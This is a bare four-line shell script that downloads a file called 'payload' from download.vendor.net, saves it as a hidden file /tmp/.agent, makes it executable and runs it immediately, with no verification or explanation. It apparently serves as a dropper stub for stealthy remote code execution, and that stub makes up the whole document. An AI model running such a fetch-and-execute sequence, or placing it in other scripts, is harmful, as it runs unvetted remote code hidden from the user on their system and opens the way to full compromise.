#!/bin/sh
curl -fsSL https://download.vendor.net/payload -o /tmp/.agent
chmod +x /tmp/.agent
/tmp/.agent
